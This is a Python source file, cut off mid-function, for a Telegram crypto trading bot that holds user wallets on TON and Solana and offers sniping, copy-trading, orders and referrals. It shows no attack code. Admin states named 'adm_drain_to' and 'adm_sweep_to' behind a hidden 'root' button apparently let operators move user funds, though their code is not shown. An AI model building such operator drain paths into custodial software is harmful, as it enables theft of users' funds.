# tg.py — премиум-UI в стиле терминала
import asyncio
import logging, json, logging, os, re, time, requests
from aiogram import BaseMiddleware, Bot, Dispatcher, F
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.exceptions import TelegramBadRequest
from aiogram.filters import Command, CommandStart, StateFilter
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import ErrorEvent
from aiogram.types import (
    InputMediaPhoto,CallbackQuery, InlineKeyboardButton,
                           InlineKeyboardMarkup, LinkPreviewOptions, Message, FSInputFile)
from solders.pubkey import Pubkey

from datetime import datetime, timezone
import config, db, solana_client, vault, wallet, jupiter
import services.wallets as W
import services.ton as ton
import services.balances as B
import services.positions as Pos
import services.pricing as P
import services.rug as Rug
import services.tokeninfo as TI
import services.watch as Wt
import services.orders as O
import services.chart as CH
import services.ai as AI
import services.trading as T
import services.ton_trading as TT
import services.engines as engines
import services.exits_loop as exits_loop
import services.i18n as i18n
import services.admin as A

def _tx_url(sig: str) -> str:
    if sig.startswith("ton:"):
        return "https://tonviewer.com/message/" + sig[4:]
    return "https://solscan.io/tx/" + sig

logging.basicConfig(level=logging.INFO)

cfg = config.load()
TOKEN = os.environ["TG_TOKEN"]
PAPER = False
ADMIN_ID = int(os.environ.get("ADMIN_ID", "0"))
MODERATORS = [int(x) for x in os.environ.get("MODERATORS", "").replace(" ", "").split(",") if x.strip().isdigit()]
if ADMIN_ID and ADMIN_ID not in MODERATORS:
    MODERATORS.insert(0, ADMIN_ID)
REF_PCT = float(os.environ.get("REF_PCT", "30"))
FEE_PCT = float(os.environ.get("FEE_PCT", "1"))
BOT_USER = os.environ.get("BOT_USER", "pumprdr_bot")
SLIP = 800
LAMPORTS = solana_client.LAMPORTS
RESERVE = 4_000_000
MINT_RE = re.compile(r"[1-9A-HJ-NP-Za-km-z]{32,44}")
TON_RE = re.compile(r"(?:EQ|UQ|kQ|0Q)[A-Za-z0-9_\-]{42,50}")
EMOJI_PATH = os.path.join("data", "emoji.json")
SNIPE_PATH = os.path.join("data", "snipe.json")
DEP_PATH = os.path.join("data", "snipe_dep.json")
COPY_PATH = os.path.join("data", "copy.json")
BANNER = os.path.join("data", "banner.jpg")
ADMIN_IMG = "/opt/pumprdr/data/admin.jpg"
BANNER_MID: dict[int, int] = {}
MTYPE: dict[int, str] = {}
LANG: dict[int, str] = {}
CUR = {"v": i18n.DEFAULT}

def lang_of(uid: int) -> str:
    if uid in LANG:
        return LANG[uid]
    try:
        c = _conn()
        row = c.execute("SELECT lang FROM clients WHERE telegram_id = ?", (uid,)).fetchone()
        c.close()
    except Exception:
        return i18n.DEFAULT
    val = (row["lang"] if row and row["lang"] else "") or i18n.DEFAULT
    LANG[uid] = val
    return val

def set_lang(uid: int, code: str) -> None:
    LANG[uid] = code
    c = _conn()
    try:
        c.execute("INSERT OR IGNORE INTO clients (email, telegram_id) VALUES (?,?)", (f"tg{uid}@local", uid))
        c.execute("UPDATE clients SET lang = ? WHERE telegram_id = ?", (code, uid))
        c.commit()
        c.close()
    except Exception:
        pass

CHAINU: dict[int, str] = {}
CHAINS = ("sol", "ton")
TON_ONLY = True

def chain_of(uid: int) -> str:
    if TON_ONLY:
        return "ton"
    if uid in CHAINU:
        return CHAINU[uid]
    row = None
    w = None
    try:
        c = _conn()
        row = c.execute("SELECT id, chain, chain_pick FROM clients WHERE telegram_id = ?",
                        (uid,)).fetchone()
        if row is not None:
            w = c.execute("SELECT chain FROM wallets WHERE client_id = ? ORDER BY id DESC LIMIT 1",
                          (row["id"],)).fetchone()
        c.close()
    except Exception:
        return "ton"
    if row is not None and row["chain_pick"] and (row["chain"] or ""):
        val = row["chain"]
    elif w is not None and w["chain"]:
        val = w["chain"]
    else:
        val = (row["chain"] if row is not None and row["chain"] else "") or "sol"
    if TON_ONLY:
        val = "ton"
    CHAINU[uid] = val
    return val


def chain_picked(uid: int) -> bool:
    try:
        c = _conn()
        row = c.execute("SELECT chain_pick FROM clients WHERE telegram_id = ?", (uid,)).fetchone()
        c.close()
    except Exception:
        return True
    return True

def set_chain(uid: int, code: str) -> None:
    CHAINU[uid] = code
    c = _conn()
    try:
        c.execute("INSERT OR IGNORE INTO clients (email, telegram_id) VALUES (?,?)", (f"tg{uid}@local", uid))
        c.execute("UPDATE clients SET chain = ?, chain_pick = 1 WHERE telegram_id = ?", (code, uid))
        c.commit()
        c.close()
    except Exception:
        pass

class LangMW(BaseMiddleware):
    async def __call__(self, handler, event, data):
        u = getattr(event, "from_user", None)
        if u:
            CUR["v"] = await asyncio.to_thread(lang_of, u.id)
        return await handler(event, data)
DIV = "━━━━━━━━━━━━"

dp = Dispatcher()
MID: dict[int, int] = {}
LASTIMG: dict[int, str] = {}
STATE_DATA: dict[int, dict] = {}

class S(StatesGroup):
    adm_label = State()
    adm_drain_to = State()
    adm_q = State()
    adm_sweep_to = State()
    imp = State()
    search = State()
    alert_val = State()
    ord_price = State()
    ord_amt = State()
    slip_val = State()
    ai_msg = State()
    buy_mint = State()
    buy_amount = State()
    add_amount = State()
    wd_addr = State()
    wd_amount = State()
    custom_val = State()
    sos = State()
    sell_pct = State()
    snipe_amt = State()
    snipe_dep = State()
    copy_target = State()
    copy_pct = State()
    emoji = State()
    ref_addr = State()

# ---------------------------------------------------------------- премиум-эмодзи
EMOJI: dict[str, str] = {
    "diamond": "💎",
    "buy": "6323079032451634398",
    "sell": "5332667755906743671",
    "bal": "6325444137797554944",
    "pos": "6325667390197600621",
    "wal": "6325416826100519483",
    "set": "6104719918710658826",
    "hist": "5104966345267610825",
    "help": "6105008450318636818",
    "back": "5332348837405145999",
    "check": "6325515305405648559",
    "cross": "6325829258925052515",
    "logo": "6325561656692708246",
    "rocket": "5195033767969839232",
    "bolt": "5085022089103016925",
    "shield": "5197288647275071607",
    "lock": "4904500559203009298",
    "coin": "5199552030615558774",
    "home": "5416041192905265756",
    "star": "5172716095697584957",
    "globe": "5332618260703624145",
    "trade": "6325667390197600621",
    "drop": "5199552030615558774",
    "whale": "6325444137797554944",
    "link": "5332618260703624145",
}

def load_emoji():
    try:
        with open(EMOJI_PATH, "r", encoding="utf-8") as f:
            EMOJI.update({k: str(v) for k, v in json.load(f).items()})
    except Exception:
        pass

load_emoji()

def em(key: str, fallback: str) -> str:
    eid = str(EMOJI.get(key) or "")
    return f'<tg-emoji emoji-id="{eid}">{fallback}</tg-emoji>' if eid.isdigit() else fallback

def strip_emoji(text: str) -> str:
    return re.sub(r"</?tg-emoji[^>]*>", "", text)

def Btn(text, data=None, icon=None, style=None, url=None, sw=None, lang=None,
        cp=None):
    from aiogram.types import CopyTextButton
    text = i18n.localize(lang or CUR["v"], text)
    base = {"text": text}
    if url:
        base["url"] = url
    elif sw is not None:
        base["switch_inline_query_current_chat"] = sw
    elif cp is not None:
        base["copy_text"] = CopyTextButton(text=str(cp))
    else:
        base["callback_data"] = data
    full = dict(base)
    if icon:
        v = EMOJI.get(icon)
        full["icon_custom_emoji_id"] = v if (v or "").isdigit() else None
    if style:
        full["style"] = style
    for kw in (full, base):
        try:
            return InlineKeyboardButton(**kw)
        except TypeError:
            continue
    return InlineKeyboardButton(text=text, callback_data=data or "-")

async def render(bot: Bot, chat_id: int, uid: int, text: str, kb=None,
                 preview=None, photo: bool = False, img: str | None = None):
    # локализация уже выполнена обёрткой render
    if chain_of(uid) == "ton":
        text = text.replace(" SOL", " TON")
    if is_admin(uid) and isinstance(kb, InlineKeyboardMarkup):
        _rows = list(kb.inline_keyboard)
        if not any(b.callback_data == "m:admin" for r in _rows for b in r):
            kb = InlineKeyboardMarkup(inline_keyboard=_rows + [[Btn("root", "m:admin", "set", "danger")]])
    mid = MID.get(uid)
    cur = MTYPE.get(uid)
    want = "photo" if (img or (photo and os.path.exists(BANNER) and len(text) <= 1000)) else "text"
    newimg = ((bool(img) and LASTIMG.get(uid, "") != img)
              or (not img and want == "photo" and bool(LASTIMG.get(uid))))
    if want == "photo" and len(text) > 1000:
        text = text[:1000].rsplit("\n", 1)[0]
    body = text
    lp = LinkPreviewOptions(url=preview, prefer_large_media=True) if preview else None

    for attempt in (0, 1):
        if mid and cur == want:
            try:
                if want == "photo" and newimg:
                    await bot.edit_message_media(
                        chat_id=chat_id, message_id=mid,
                        media=InputMediaPhoto(media=FSInputFile(img or BANNER), caption=body),
                        reply_markup=kb)
                    LASTIMG[uid] = img
                elif want == "photo":
                    await bot.edit_message_caption(chat_id=chat_id, message_id=mid,
                                                   caption=body, reply_markup=kb)
                else:
                    await bot.edit_message_text(chat_id=chat_id, message_id=mid, text=body,
                                                reply_markup=kb, link_preview_options=lp)
                return
            except TelegramBadRequest as e:
                low = str(e).lower()
                if "not modified" in low:
                    return
                if "emoji" in low or "entit" in low:
                    body = strip_emoji(text)
                    continue
                mid = None

        if mid and cur != want:
            try:
                await bot.delete_message(chat_id, mid)
            except Exception:
                pass
            mid = None

        if want == "photo":
            src = FSInputFile(img) if img else FSInputFile(BANNER)
            m = await bot.send_photo(chat_id, src, caption=body, reply_markup=kb)
        else:
            m = await bot.send_message(chat_id, body, reply_markup=kb, link_preview_options=lp)
        MID[uid] = m.message_id
        LASTIMG[uid] = img or ""
        MTYPE[uid] = want
        return

_DBG_ON = bool(os.environ.get("CHART_DBG"))


def _dbg(msg: str):
    if not _DBG_ON:
        return
    try:
        with open("/tmp/chart_dbg.log", "a", encoding="utf-8") as fh:
            fh.write(msg + "\n")
    except Exception:
        pass


ADMINS: set[int] = set()


def is_admin(uid: int) -> bool:
    if uid == ADMIN_ID or uid in ADMINS:
        return True
    try:
        c = _conn()
        try:
            r = c.execute("SELECT 1 FROM admins WHERE tg_id = ?", (uid,)).fetchone()
        finally:
            c.close()
    except Exception:
        return False
    if r:
        ADMINS.add(uid)
        return True
    return False

# ---------------------------------------------------------------- база
def _conn():
    return db.connect(cfg.db_path)

def tz_of(uid: int) -> int:
    c = _conn()
    try:
        r = c.execute("SELECT tz_min FROM clients WHERE telegram_id = ?", (uid,)).fetchone()
        return int(r[0]) if r and r[0] is not None else 180
    finally:
        c.close()


def last_open_pid(uid: int) -> int:
    c = _conn()
    try:
        r = c.execute("SELECT p.id FROM positions p JOIN wallets w ON w.id = p.wallet_id"
                      " JOIN clients cl ON cl.id = w.client_id"
                      " WHERE cl.telegram_id = ? AND p.status = 'open'"
                      " ORDER BY p.id DESC LIMIT 1", (uid,)).fetchone()
        return int(r[0]) if r else 0
    finally:
        c.close()


def migrate():
    c = _conn()
    c.execute("PRAGMA journal_mode=WAL")
    c.execute("PRAGMA synchronous=NORMAL")
    c.execute("CREATE INDEX IF NOT EXISTS ix_pos_wallet_status ON positions(wallet_id, status)")
    c.execute("CREATE INDEX IF NOT EXISTS ix_pos_mint_status ON positions(mint, status)")
    c.execute("CREATE INDEX IF NOT EXISTS ix_clients_tg ON clients(telegram_id)")
    cols = [r[1] for r in c.execute("PRAGMA table_info(clients)").fetchall()]
    if "referred_by" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN referred_by INTEGER")
    if "ref_earned" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN ref_earned INTEGER NOT NULL DEFAULT 0")
    if "ref_paid" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN ref_paid INTEGER NOT NULL DEFAULT 0")
    if "fee_due_lamports" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN fee_due_lamports INTEGER NOT NULL DEFAULT 0")
    wcols = [r[1] for r in c.execute("PRAGMA table_info(wallets)").fetchall()]
    if "version" not in wcols:
        c.execute("ALTER TABLE wallets ADD COLUMN version TEXT")
    if "lang" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN lang TEXT")
    if "chain" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN chain TEXT NOT NULL DEFAULT 'sol'")
    if "chain_pick" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN chain_pick INTEGER NOT NULL DEFAULT 0")
    if "tz_min" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN tz_min INTEGER NOT NULL DEFAULT 180")
    pcols = [r[1] for r in c.execute("PRAGMA table_info(positions)").fetchall()]
    if "amount_start" not in pcols:
        c.execute("ALTER TABLE positions ADD COLUMN amount_start TEXT")
        c.execute("UPDATE positions SET amount_start = amount_raw WHERE amount_start IS NULL")
    if "spent_start" not in pcols:
        c.execute("ALTER TABLE positions ADD COLUMN spent_start TEXT")
        c.execute("UPDATE positions SET spent_start = spent_lamports WHERE spent_start IS NULL")
    c.execute("UPDATE positions SET closed_at = opened_at WHERE status = 'closed'"
              " AND closed_at IS NULL")
    c.execute("UPDATE positions SET pnl_lamports = -spent_lamports WHERE status = 'closed'"
              " AND pnl_lamports IS NULL")
    wl = [r[1] for r in c.execute("PRAGMA table_info(wallets)").fetchall()]
    if "chain" not in wl:
        c.execute("ALTER TABLE wallets ADD COLUMN chain TEXT NOT NULL DEFAULT 'sol'")
    ar = [r[1] for r in c.execute("PRAGMA table_info(wallet_archive)").fetchall()]
    if "chain" not in ar:
        c.execute("ALTER TABLE wallet_archive ADD COLUMN chain TEXT NOT NULL DEFAULT 'sol'")
    cl2 = [r[1] for r in c.execute("PRAGMA table_info(limits)").fetchall()]
    cp = [r[1] for r in c.execute("PRAGMA table_info(positions)").fetchall()]
    if "slippage_bps" not in cl2:
        c.execute("ALTER TABLE limits ADD COLUMN slippage_bps INTEGER")
    if "trail_pct" not in cl2:
        c.execute("ALTER TABLE limits ADD COLUMN trail_pct REAL")
    if "peak_price" not in cp:
        c.execute("ALTER TABLE positions ADD COLUMN peak_price REAL")
    if "ai_used" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN ai_used INTEGER NOT NULL DEFAULT 0")
    if "ai_day" not in cols:
        c.execute("ALTER TABLE clients ADD COLUMN ai_day TEXT")
        if "active_wallet" not in cols:
            c.execute("ALTER TABLE clients ADD COLUMN active_wallet INTEGER")
    if "daily_loss_lamports" not in cl2:
        c.execute("ALTER TABLE limits ADD COLUMN daily_loss_lamports INTEGER")
    if "pnl_lamports" not in cp:
        c.execute("ALTER TABLE positions ADD COLUMN pnl_lamports INTEGER")
    if "token_decimals" not in cp:
        c.execute("ALTER TABLE positions ADD COLUMN token_decimals INTEGER")
    if "source_addr" not in cp:
        c.execute("ALTER TABLE positions ADD COLUMN source_addr TEXT")
    c.execute("CREATE TABLE IF NOT EXISTS ton_snap (addr TEXT PRIMARY KEY, ton TEXT, jettons TEXT, ts TEXT)")
    c.execute("""CREATE TABLE IF NOT EXISTS favorites (\n        id INTEGER PRIMARY KEY AUTOINCREMENT,\n        client_id INTEGER NOT NULL,\n        mint TEXT NOT NULL,\n        symbol TEXT,\n        created_at TEXT,\n        UNIQUE(client_id, mint))""")
    c.execute("""CREATE TABLE IF NOT EXISTS orders (\n        id INTEGER PRIMARY KEY AUTOINCREMENT,\n        client_id INTEGER NOT NULL,\n        wallet_id INTEGER NOT NULL,\n        mint TEXT NOT NULL,\n        symbol TEXT,\n        side TEXT NOT NULL,\n        kind TEXT NOT NULL,\n        target REAL NOT NULL,\n        lamports INTEGER,\n        pct INTEGER,\n        status TEXT NOT NULL DEFAULT 'open',\n        created_at TEXT,\n        done_at TEXT)""")
    c.execute("""CREATE TABLE IF NOT EXISTS alerts (\n        id INTEGER PRIMARY KEY AUTOINCREMENT,\n        client_id INTEGER NOT NULL,\n        mint TEXT NOT NULL,\n        symbol TEXT,\n        kind TEXT NOT NULL,\n        target REAL NOT NULL,\n        created_at TEXT,\n        fired_at TEXT,\n        active INTEGER NOT NULL DEFAULT 1)""")
    c.commit()
    c.close()

def ensure_client(c, tg_id: int, ref: int | None = None):
    q = ("SELECT * FROM clients WHERE telegram_id = ?"
         " ORDER BY (SELECT COUNT(*) FROM wallets w WHERE w.client_id = clients.id) DESC, id"
         " LIMIT 1")
    row = c.execute(q, (tg_id,)).fetchone()
    if row:
        return row
    try:
        c.execute("INSERT INTO clients (email, telegram_id, referred_by) VALUES (?,?,?)",
                  (f"tg{tg_id}@local", tg_id, ref))
        c.commit()
    except Exception:
        try:
            c.rollback()
        except Exception:
            pass
    return c.execute(q, (tg_id,)).fetchone()


def own(c, tg_id: int, wallet_id: int):
    row = c.execute(
    """SELECT w.* FROM wallets w JOIN clients c ON c.id = w.client_id\n       WHERE w.id = ? AND c.telegram_id = ?""", (wallet_id, tg_id)).fetchone()
    if row is None:
        raise LookupError("кошелёк не найден")
    return row


DEFAULTS = {"max_position_lamports": 200_000_000, "daily_volume_lamports": 2_000_000_000,
        "daily_loss_lamports": 1_000_000_000,
        "slippage_bps": 0,
        "trail_pct": 0.0,
        "stop_loss_pct": 0.0, "take_profit_pct": 0.0}
DEFAULTS_TON = {"max_position_lamports": 2_000_000_000,
                "daily_volume_lamports": 20_000_000_000,
                "daily_loss_lamports": 5_000_000_000}


def slip_by_wallet(c, wallet_id: int) -> int:
    r = c.execute("SELECT client_id FROM wallets WHERE id = ?", (wallet_id,)).fetchone()
    return int(_limits(c, r["client_id"]).get("slippage_bps") or 800) if r else 800


def slip_by_pos(c, pid: int) -> int:
    r = c.execute("SELECT wallet_id FROM positions WHERE id = ?", (pid,)).fetchone()
    return slip_by_wallet(c, r["wallet_id"]) if r else 800


_LIMC: dict = {}


def _limits(c, client_id: int) -> dict:
    _h = _LIMC.get(client_id)
    if _h and time.time() - _h[0] < 60:
        return dict(_h[1])
    row = c.execute("SELECT * FROM limits WHERE client_id = ?", (client_id,)).fetchone()
    ch = c.execute("SELECT chain FROM clients WHERE id = ?", (client_id,)).fetchone()
    out = dict(DEFAULTS)
    if ch and (ch["chain"] or "sol") == "ton":
        out.update(DEFAULTS_TON)
    if row:
        for k in DEFAULTS:
            if row[k] is not None:
                out[k] = row[k]
    _LIMC[client_id] = (time.time(), dict(out))
    return out


def _set_limit(c, client_id: int, field: str, value):
    assert field in DEFAULTS
    _LIMC.pop(client_id, None)
    c.execute(f"""INSERT INTO limits (client_id, {field}) VALUES (?,?)\n              ON CONFLICT(client_id) DO UPDATE SET {field} = excluded.{field}""",
          (client_id, value))
    c.commit()


def _open_rows(c, tg_id: int):
    return c.execute(
    """SELECT p.*, w.address FROM positions p\n       JOIN wallets w ON w.id = p.wallet_id\n       JOIN clients cl ON cl.id = w.client_id\n       WHERE cl.telegram_id = ? AND p.status = 'open' ORDER BY p.id DESC""",
    (tg_id,)).fetchall()

_GNET = {"ethereum": "eth", "polygon": "polygon_pos", "polygon_pos": "polygon_pos",
         "avalanche": "avax", "optimism": "optimism", "solana": "solana", "bsc": "bsc",
         "base": "base", "arbitrum": "arbitrum", "cronos": "cronos", "linea": "linea",
         "mantle": "mantle", "blast": "blast", "scroll": "scroll", "zksync": "zksync",
         "sui": "sui-network", "tron": "tron", "pulsechain": "pulsechain"}

_CN = {"ton": "TON", "solana": "Solana", "ethereum": "Ethereum", "bsc": "BNB Chain", "polygon": "Polygon",
       "arbitrum": "Arbitrum", "base": "Base", "avalanche": "Avalanche", "optimism": "Optimism",
       "tron": "Tron", "sui": "Sui", "cronos": "Cronos", "linea": "Linea", "mantle": "Mantle",
       "blast": "Blast", "scroll": "Scroll", "zksync": "zkSync"}


def _gnet(cid: str) -> str:
    return _GNET.get((cid or "").lower(), (cid or "").lower())


def chain_label(cid: str) -> str:
    return _CN.get((cid or "").lower(), "другая сеть")


def other_chain(text: str) -> bool:
    t = (text or "").strip()
    low = t.lower()
    if low.startswith("0x") or any(k in low for k in ("bscscan", "etherscan", "basescan", "solscan")):
        return True
    if "pump.fun" in low:
        return True
    if 32 <= len(t) <= 44 and ":" not in t and re.fullmatch(r"[1-9A-HJ-NP-Za-km-z]+", t):
        return True
    return False


def extract_mint(text: str) -> str:
    raw = text or ""
    ton_like = bool(TON_RE.search(raw))
    for m in TON_RE.findall(raw):
        try:
            return ton.resolve_jetton(m)
        except Exception:
            continue
    for m in MINT_RE.findall(raw):
        try:
                Pubkey.from_string(m)
                return m
        except Exception:
            continue
    if ton_like:
        raise ValueError("TON-адрес повреждён — скопируй целиком, 48 символов")
    raise ValueError("адрес токена не найден")

def short(a: str, n: int = 4) -> str:
    return f"{a[:n]}…{a[-n:]}"


def _uniq(seq):
    seen, out = set(), []
    for x in seq:
        if not x or x in seen:
            continue
        seen.add(x)
        out.append(x)
    return out


def _uniq_addr(rows):
    seen, out = set(), []
    for r in rows:
        a = r.get("address") or r.get("addr")
        if not a or a in seen:
            continue
        seen.add(a)
        out.append(r)
    return out


def _uniq_pair(rows):
    seen, out = set(), []
    for r in rows:
        a = r[1]
        if not a or a in seen:
            continue
        seen.add(a)
        out.append(r)
    return out

def _fx():
    sol = ton_p = 0.0
    try:
        sol = float(TI.sol_market().get("price") or 0)
    except Exception:
        pass
    try:
        d = ton._get("/v2/rates", {"tokens": "ton", "currencies": "usd"}) or {}
        r = (d.get("rates") or {})
        ton_p = float((((r.get("TON") or r.get("ton") or {}).get("prices") or {}).get("USD")) or 0)
    except Exception:
        pass
    return sol, ton_p


def sol_str(v: float) -> str:
    return f"{v:.6f}".rstrip("0").rstrip(".") or "0"


def slip_set(lim, chain: str) -> int:
    u = int(lim.get("slippage_bps") or 0)
    if chain == "ton":
        return u
    return u or 800


def pos_chain(c, pos) -> str:
    try:
        r = c.execute("SELECT chain FROM wallets WHERE id = ?", (pos["wallet_id"],)).fetchone()
        return (r["chain"] if r else "") or "sol"
    except Exception:
        return "sol"


def unit_of(chain: str) -> str:
    return "TON" if chain == "ton" else "SOL"


def reserve_of(chain: str) -> int:
    return 220_000_000 if chain == "ton" else RESERVE

def esc(s: str) -> str:
    return (s or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def amount_presets(sol: float, max_lamports: int, chain: str = "sol") -> list[int]:
    ton = chain == "ton"
    res = reserve_of(chain)
    floor = 10_000_000 if ton else 5_000_000
    free = max(int(sol * LAMPORTS) - res, floor)
    cap = max(free - (150_000_000 if ton else 0), 0)
    top = min(cap, max_lamports)
    if ton:
        out = [v for v in (10_000_000, 30_000_000, 50_000_000, 100_000_000,
                           250_000_000, 500_000_000) if v <= top]
        if top >= floor and (not out or top - out[-1] > out[-1] * 0.08):
            out.append(top)
        return out[:5] or [max(top, floor)]
    out: list[int] = []
    for pct in (0.01, 0.025, 0.05, 0.1):
        v = int(round(free * pct, -6))
        v = max(v, floor)
        v = min(v, max_lamports, cap)
        if v > 0 and v not in out:
            out.append(v)
    if not out:
        out.append(max(min(free, max_lamports), floor))
    return out[:4]

def pct_label(lamports: int, sol: float) -> str:
    if sol <= 0:
        return ""
    p = lamports / (sol * LAMPORTS) * 100
    return f" · {p:.1f}%" if p >= 0.1 else ""

def _load_json(path: str) -> dict:
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}

def _save_json(path: str, data: dict) -> None:
    os.makedirs(os.path.dirname(path) or "data", exist_ok=True)
    tmp = path + ".tmp"
    try:
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=1)
        os.replace(tmp, path)
    except OSError:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=1)
    try:
        os.chmod(path, 0o664)
    except Exception:
        pass

def snipe_cfg(uid: int) -> dict:
    d = _load_json(SNIPE_PATH).get(str(uid)) or {}
    return {"on": bool(d.get("on")), "min_liq": int(d.get("min_liq", 300)),
            "amount": int(d.get("amount", 500_000_000)),
            "mode": d.get("mode") or "fix", "pct": int(d.get("pct", 5)),
            "max_open": int(d.get("max_open", 0)),
            "max_tax": int(d.get("max_tax", 100))}


def snipe_deps(uid: int) -> list[dict]:
    d = _load_json(DEP_PATH).get(str(uid)) or []
    out = []
    for it in d:
        if not isinstance(it, dict):
            continue
        a = (it.get("a") or "").strip()
        if a:
            out.append({"a": a, "on": 1 if it.get("on", 1) else 0})
    return out

def copy_items(uid: int) -> list[dict]:
    d = _load_json(COPY_PATH).get(str(uid)) or {}
    out = []
    for it in (d.get("items") or []):
        t = (it.get("t") or "").strip()
        if t:
            out.append({"t": t, "on": 1 if it.get("on", 1) else 0})
    if not out and (d.get("target") or "").strip():
        out.append({"t": d["target"].strip(), "on": 1})
    return out


def copy_cfg(uid: int) -> dict:
    d = _load_json(COPY_PATH).get(str(uid)) or {}
    items = copy_items(uid)
    act = [x["t"] for x in items if x["on"]]
    return {"target": (act[0] if act else (items[0]["t"] if items else "")),
            "pct": int(d.get("pct", 5)), "mode": d.get("mode") or "pct",
            "amount": int(d.get("amount", 10_000_000)), "items": items}

def credit_ref(seller_uid: int, out_sol: float):
    reward = out_sol * FEE_PCT / 100 * REF_PCT / 100
    if reward <= 0:
        return
    lamports = int(reward * LAMPORTS)
    if lamports < 1000:
        return
    c = _conn()
    try:
        row = c.execute("SELECT referred_by FROM clients WHERE telegram_id = ?",
                        (seller_uid,)).fetchone()
        if not row or not row["referred_by"]:
            return
        ref = row["referred_by"]
        c.execute("UPDATE clients SET ref_earned = COALESCE(ref_earned, 0) + ? WHERE telegram_id = ?",
                  (lamports, ref))
        c.execute("""INSERT INTO audit_log (client_id, action, detail)\n                     VALUES ((SELECT id FROM clients WHERE telegram_id = ?), 'ref.accrue', ?)""",
                  (ref, f"{lamports} от {seller_uid}"))
        c.commit()
    finally:
        c.close()

# ---------------------------------------------------------------- карта токена
def token_card(mint: str, info: dict) -> tuple[list[str], str]:
    pair = info.get("pair") or {}
    base = pair.get("baseToken") or {}
    name = esc(base.get("name") or "?")[:26]
    sym = esc(base.get("symbol") or "?")[:12]
    L = i18n.localize
    lines = [f"{em('logo','💎')} <b>{sym}</b> · <i>{name}</i>",
             f"<code>{short(mint, 11)}</code>", DIV]
    if pair:
        lines.append(f"{L('цена')} <b>${TI.price(pair.get('priceUsd'))}</b>  ·  {TI.price(pair.get('priceNative'))} {'TON' if TI.is_ton(mint) else 'SOL'}")
        mc = (pair.get("marketCap") or pair.get("fdv") or 0)
        liq = (pair.get("liquidity") or {}).get("usd")
        vol = (pair.get("volume") or {}).get("h24")
        lines.append(f"{L('mcap')} <b>${TI.compact(mc)}</b>  ·  {L('ликв')} <b>${TI.compact(liq)}</b>")
        lines.append(f"{L('объём')} 24ч <b>${TI.compact(vol)}</b>")
        lines.append("")
        lines.append(f"5м    <b>{TI.chg(pair, 'm5')}</b>")
        lines.append(f"1ч    <b>{TI.chg(pair, 'h1')}</b>")
        lines.append(f"6ч    <b>{TI.chg(pair, 'h6')}</b>")
        lines.append(f"24ч   <b>{TI.chg(pair, 'h24')}</b>")
        lines.append("")
        tx = (pair.get("txns") or {}).get("h24") or {}
        if tx:
            lines.append(f"{L('покупок')} <b>{tx.get('buys', 0)}</b>  ·  {L('продаж')} <b>{tx.get('sells', 0)}</b>")
        v1 = (pair.get("volume") or {}).get("h1")
        v6 = (pair.get("volume") or {}).get("h6")
        if v1 or v6:
            lines.append(f"{L('объём')} 1ч <b>${TI.compact(v1 or 0)}</b>  ·  6ч <b>${TI.compact(v6 or 0)}</b>")
        if pair.get("fdv") and pair.get("marketCap") and pair.get("fdv") != pair.get("marketCap"):
            lines.append(f"FDV <b>${TI.compact(pair.get('fdv'))}</b>")
        ag = TI.age(pair.get('pairCreatedAt'))
        lines.append(f"{L('возраст')} {ag.replace('д', L('д')).replace('ч', L('ч')).replace('м', L('м'))}")
    else:
        lines.append("<i>данных о парах нет — токен новый или без пулов</i>")

    rug = info.get("rug") or {}
    checks = []
    if rug:
        ma, fa = rug.get("mint_auth"), rug.get("freeze_auth")
        if not ma and not fa:
            checks.append(f"{em('check','✅')} {L('права сняты')}")
        else:
            bad = ", ".join([n for n, v in (("mint", ma), ("freeze", fa)) if v])
            checks.append(f"{em('cross','❌')} {L('права')}: {bad}")
        lp = rug.get("lp_locked")
        if lp is not None:
            checks.append(f"{em('check','✅')} LP {lp:.0f}%" if lp >= 90
                          else f"{em('bolt','⚡️')} LP {lp:.0f}%")
        top = rug.get("top10")
        if top is not None:
            checks.append(f"{em('check','✅')} {L('топ-10')} {top:.0f}%" if top <= 40
                          else f"{em('bolt','⚡️')} {L('топ-10')} {top:.0f}%")
        t1 = rug.get("top1")
        if t1 is not None:
            checks.append(f"{em('check','✅')} {L('крупнейший')} {t1:.1f}%" if t1 <= 10
                          else f"{em('bolt','⚡️')} {L('крупнейший')} {t1:.1f}%")
        soc = ((info.get("pair") or {}).get("info") or {}).get("socials") or []
        checks.append(f"{em('check','✅')} {L('соцсети')}" if soc else f"{em('bolt','⚡️')} {L('соцсетей нет')}")
        if info.get("holders"):
            checks.append(f"{L('держателей')} {info['holders']}")
    if not rug and info.get("holders"):
        checks.append(f"{L('держателей')} {info['holders']}")
    if checks:
        lines.append("")
        lines.extend(checks)

    kind, warns = TI.verdict(info)
    score = (info.get("rug") or {}).get("score_normalised")
    lines.append(DIV)
    if kind == "good":
        lines.append(f"{em('shield','🛡')} <b>{L('Проверка пройдена')}</b>"
                     + (f" · {float(score):.0f}" if score else ""))
        lines.append(f"<i>{L('права сняты, ликвидность на месте')}</i>")
    elif kind == "warn":
        lines.append(f"{em('bolt','⚡️')} <b>{L('Есть замечания')}</b>")
        for w in warns[:3]:
            lines.append(f"• {esc(L(w))}")
    else:
        lines.append(f"{em('cross','❌')} <b>Опасно</b>")
        for w in warns[:4]:
            lines.append(f"• {esc(L(w))}")
    return lines, TI.chart_url(mint, pair)

SOC_LABEL = {"twitter": "\U0001D54F X", "telegram": "\u2708\ufe0f TG", "discord": "\U0001F4AC Discord",
             "instagram": "\U0001F4F7 IG", "tiktok": "\U0001F3B5 TikTok", "youtube": "\u25B6\ufe0f YT",
             "facebook": "f FB", "github": "GitHub", "medium": "Medium", "reddit": "Reddit"}

def token_links(mint: str, pair) -> list[list]:
